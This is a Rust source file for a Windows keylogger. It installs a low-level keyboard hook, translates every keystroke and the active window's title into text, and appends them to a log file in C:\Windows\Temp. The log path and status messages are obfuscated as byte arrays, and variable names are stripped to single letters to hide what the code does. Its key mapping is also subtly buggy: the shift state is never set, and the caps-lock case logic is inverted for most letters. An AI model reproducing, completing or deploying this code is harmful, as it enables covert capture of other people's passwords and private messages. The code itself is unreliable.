use std::ptr::null_mut;
use std::fs::OpenOptions;
use std::io::Write;
use winapi::shared::minwindef::{LPARAM, LRESULT, WPARAM};
use winapi::um::libloaderapi::GetModuleHandleW;
use winapi::um::winuser::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetKeyState, GetMessageW, GetWindowTextW, TranslateMessage, UnhookWindowsHookEx,
    HC_ACTION, KBDLLHOOKSTRUCT, VK_ADD, VK_BACK, VK_CANCEL, VK_CAPITAL, VK_CLEAR, VK_CONTROL, VK_DECIMAL, VK_DELETE, VK_DIVIDE, VK_DOWN, VK_END,
    VK_ESCAPE, VK_HELP, VK_HOME, VK_INSERT, VK_LCONTROL, VK_LEFT, VK_LSHIFT, VK_LWIN, VK_MENU, VK_MULTIPLY, VK_NEXT, VK_NUMLOCK, VK_NUMPAD0, VK_NUMPAD1,
    VK_NUMPAD2, VK_NUMPAD3, VK_NUMPAD4, VK_NUMPAD5, VK_NUMPAD6, VK_NUMPAD7, VK_NUMPAD8, VK_NUMPAD9, VK_OEM_1, VK_OEM_2, VK_OEM_3, VK_OEM_4, VK_OEM_5,
    VK_OEM_6, VK_OEM_7, VK_OEM_CLEAR, VK_OEM_COMMA, VK_OEM_MINUS, VK_OEM_PERIOD, VK_OEM_PLUS, VK_PAUSE, VK_PLAY, VK_PRINT, VK_PRIOR, VK_RCONTROL, VK_RETURN,
    VK_RIGHT, VK_RSHIFT, VK_RWIN, VK_SCROLL, VK_SELECT, VK_SEPARATOR, VK_SHIFT, VK_SLEEP, VK_SNAPSHOT, VK_SPACE, VK_SUBTRACT, VK_TAB, VK_UP, VK_ZOOM, WM_KEYDOWN,
    WM_KEYUP, WM_SYSKEYDOWN
};

static mut a: bool = false;
static mut b: *mut winapi::shared::windef::HWND__ = std::ptr::null_mut();
static mut c: winapi::shared::windef::HHOOK = std::ptr::null_mut();

unsafe extern "system" fn d(e: i32, f: WPARAM, g: LPARAM) -> LRESULT {
    if e == HC_ACTION {
        let h = &*(g as *const KBDLLHOOKSTRUCT);
        if f == WM_KEYDOWN as usize || f == WM_SYSKEYDOWN as usize {
            let i = (GetKeyState(VK_CAPITAL) & 0x0001) != 0;
            let j = GetForegroundWindow();
            if j != b {
                b = j;
                let mut k = vec![0u16; 256];
                GetWindowTextW(j, k.as_mut_ptr(), 256);
                let l = String::from_utf16_lossy(&k);
                m(&format!("\n\n[Window: {}]\n", l.trim_end_matches('\0')));
            }
            let n = match h.vkCode as i32 {
                0x41 => if i { if a { "A" } else { "a" } } else { if a { "A" } else { "a" } },
                0x42 => if i { if a { "B" } else { "b" } } else { if a { "B" } else { "b" } },
                0x43 => if i { if a { "c" } else { "C" } } else { if a { "C" } else { "c" } },
                0x44 => if i { if a { "d" } else { "D" } } else { if a { "D" } else { "d" } },
                0x45 => if i { if a { "e" } else { "E" } } else { if a { "E" } else { "e" } },
                0x46 => if i { if a { "f" } else { "F" } } else { if a { "F" } else { "f" } },
                0x47 => if i { if a { "g" } else { "G" } } else { if a { "G" } else { "g" } },
                0x48 => if i { if a { "h" } else { "H" } } else { if a { "H" } else { "h" } },
                0x49 => if i { if a { "i" } else { "I" } } else { if a { "I" } else { "i" } },
                0x4A => if i { if a { "j" } else { "J" } } else { if a { "J" } else { "j" } },
                0x4B => if i { if a { "k" } else { "K" } } else { if a { "K" } else { "k" } },
                0x4C => if i { if a { "l" } else { "L" } } else { if a { "L" } else { "l" } },
                0x4D => if i { if a { "m" } else { "M" } } else { if a { "M" } else { "m" } },
                0x4E => if i { if a { "n" } else { "N" } } else { if a { "N" } else { "n" } },
                0x4F => if i { if a { "o" } else { "O" } } else { if a { "O" } else { "o" } },
                0x50 => if i { if a { "p" } else { "P" } } else { if a { "P" } else { "p" } },
                0x51 => if i { if a { "q" } else { "Q" } } else { if a { "Q" } else { "q" } },
                0x52 => if i { if a { "r" } else { "R" } } else { if a { "R" } else { "r" } },
                0x53 => if i { if a { "s" } else { "S" } } else { if a { "S" } else { "s" } },
                0x54 => if i { if a { "t" } else { "T" } } else { if a { "T" } else { "t" } },
                0x55 => if i { if a { "u" } else { "U" } } else { if a { "U" } else { "u" } },
                0x56 => if i { if a { "v" } else { "V" } } else { if a { "V" } else { "v" } },
                0x57 => if i { if a { "w" } else { "W" } } else { if a { "W" } else { "w" } },
                0x58 => if i { if a { "x" } else { "X" } } else { if a { "X" } else { "x" } },
                0x59 => if i { if a { "y" } else { "Y" } } else { if a { "Y" } else { "y" } },
                0x5A => if i { if a { "z" } else { "Z" } } else { if a { "Z" } else { "z" } },
                VK_SLEEP => "[SLEEP]",
                VK_NUMPAD0 => "0",
                VK_NUMPAD1 => "1",
                VK_NUMPAD2 => "2",
                VK_NUMPAD3 => "3",
                VK_NUMPAD4 => "4",
                VK_NUMPAD5 => "5",
                VK_NUMPAD6 => "6",
                VK_NUMPAD7 => "7",
                VK_NUMPAD8 => "8",
                VK_NUMPAD9 => "9",
                VK_MULTIPLY => "*",
                VK_ADD => "+",
                VK_SEPARATOR => "-",
                VK_SUBTRACT => "-",
                VK_DECIMAL => ".",
                VK_DIVIDE => "/",
                0x70 => "[F1]",
                0x71 => "[F2]",
                0x72 => "[F3]",
                0x73 => "[F4]",
                0x74 => "[F5]",
                0x75 => "[F6]",
                0x76 => "[F7]",
                0x77 => "[F8]",
                0x78 => "[F9]",
                0x79 => "[F10]",
                0x7A => "[F11]",
                0x7B => "[F12]",
                0x7C => "[F13]",
                0x7D => "[F14]",
                0x7E => "[F15]",
                0x7F => "[F16]",
                0x80 => "[F17]",
                0x81 => "[F18]",
                0x82 => "[F19]",
                0x83 => "[F20]",
                0x84 => "[F21]",
                0x85 => "[F22]",
                0x86 => "[F23]",
                0x87 => "[F24]",
                VK_NUMLOCK => "[NUM-LOCK]",
                VK_SCROLL => "[SCROLL-LOCK]",
                VK_BACK => "[BACK]",
                VK_TAB => "[TAB]",
                VK_CLEAR => "[CLEAR]",
                VK_RETURN => "[ENTER]",
                VK_SHIFT => "[SHIFT]",
                VK_CONTROL => "[CTRL]",
                VK_MENU => "[ALT]",
                VK_PAUSE => "[PAUSE]",
                VK_CAPITAL => "[CAP-LOCK]",
                VK_ESCAPE => "[ESC]",
                VK_SPACE => "[SPACE]",
                VK_PRIOR => "[PAGEUP]",
                VK_NEXT => "[PAGEDOWN]",
                VK_END => "[END]",
                VK_HOME => "[HOME]",
                VK_LEFT => "[LEFT]",
                VK_UP => "[UP]",
                VK_RIGHT => "[RIGHT]",
                VK_DOWN => "[DOWN]",
                VK_SELECT => "[SELECT]",
                VK_PRINT => "[PRINT]",
                VK_SNAPSHOT => "[PRTSCRN]",
                VK_INSERT => "[INS]",
                VK_DELETE => "[DEL]",
                VK_HELP => "[HELP]",
                0x30 => if a { "!" } else { "1" },
                0x31 => if a { "@" } else { "2" },
                0x32 => if a { "#" } else { "3" },
                0x33 => if a { "$" } else { "4" },
                0x34 => if a { "%" } else { "5" },
                0x35 => if a { "^" } else { "6" },
                0x36 => if a { "&" } else { "7" },
                0x37 => if a { "*" } else { "8" },
                0x38 => if a { "(" } else { "9" },
                0x39 => if a { ")" } else { "0" },
                VK_LWIN => "[WIN]",
                VK_RWIN => "[WIN]",
                VK_LSHIFT => "[SHIFT]",
                VK_RSHIFT => "[SHIFT]",
                VK_LCONTROL => "[CTRL]",
                VK_RCONTROL => "[CTRL]",
                VK_OEM_1 => if a { ":" } else { ";" },
                VK_OEM_PLUS => if a { "+" } else { "=" },
                VK_OEM_COMMA => if a { "<" } else { "," },
                VK_OEM_MINUS => if a { "_" } else { "-" },
                VK_OEM_PERIOD => if a { ">" } else { "." },
                VK_OEM_2 => if a { "?" } else { "/" },
                VK_OEM_3 => if a { "~" } else { "`" },
                VK_OEM_4 => if a { "{" } else { "[" },
                VK_OEM_5 => if a { "\\" } else { "|" },
                VK_OEM_6 => if a { "}" } else { "]" },
                VK_OEM_7 => if a { "\"" } else { "'" },
                VK_PLAY => "[PLAY]",
                VK_ZOOM => "[ZOOM]",
                VK_OEM_CLEAR => "[CLEAR]",
                VK_CANCEL => "[CTRL-C]",
                _ => "[UNKNOWN]",
            };
            m(n);
        }
        if f == WM_KEYUP as usize && (h.vkCode == VK_LSHIFT as u32 || h.vkCode == VK_RSHIFT as u32) {
            a = false;
        }
    }
    CallNextHookEx(c, e, f, g)
}

fn m(n: &str) {
    let o = [67, 58, 92, 87, 105, 110, 100, 111, 119, 115, 92, 84, 101, 109, 112, 92, 108, 111, 103, 46, 116, 120, 116].iter().map(|&p| p as char).collect::<String>();
    if let Ok(mut q) = OpenOptions::new().create(true).append(true).open(o) {
        writeln!(q, "{}", n).unwrap();
    }
}

unsafe fn r() {
    UnhookWindowsHookEx(c);
}

fn main() {
    unsafe {
        let s1 = [42, 93, 32, 76, 111, 103, 103, 101, 114, 32, 115, 116, 97, 114, 116, 101, 100].iter().map(|&s| s as char).collect::<String>();
        println!("{}", s1);
        let t = GetModuleHandleW(null_mut());
        if t.is_null() {
            let s2 = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 103, 101, 116, 32, 109, 111, 100, 117, 108, 101, 32, 104, 97, 110, 100, 108, 101].iter().map(|&u| u as char).collect::<String>();
            println!("{}", s2);
            return;
        }
        c = winapi::um::winuser::SetWindowsHookExW(
            winapi::um::winuser::WH_KEYBOARD_LL,
            Some(d),
            t,
            0,
        );
        if c.is_null() {
            let s3 = [70, 97, 105, 108, 101, 100, 32, 116, 111, 32, 115, 101, 116, 32, 104, 111, 111, 107].iter().map(|&v| v as char).collect::<String>();
            println!("{}", s3);
            return;
        }
        let s4 = [42, 93, 32, 75, 101, 121, 67, 97, 112, 116, 117, 114, 101, 32, 115, 116, 97, 114, 116, 101, 100, 32, 104, 97, 110, 100, 108, 101, 114, 32, 115, 101, 116].iter().map(|&w| w as char).collect::<String>();
        println!("{}", s4);
        let mut x = std::mem::zeroed();
        while GetMessageW(&mut x, null_mut(), 0, 0) > 0 {
            TranslateMessage(&x);
            DispatchMessageW(&x);
        }
        r();
    }
}
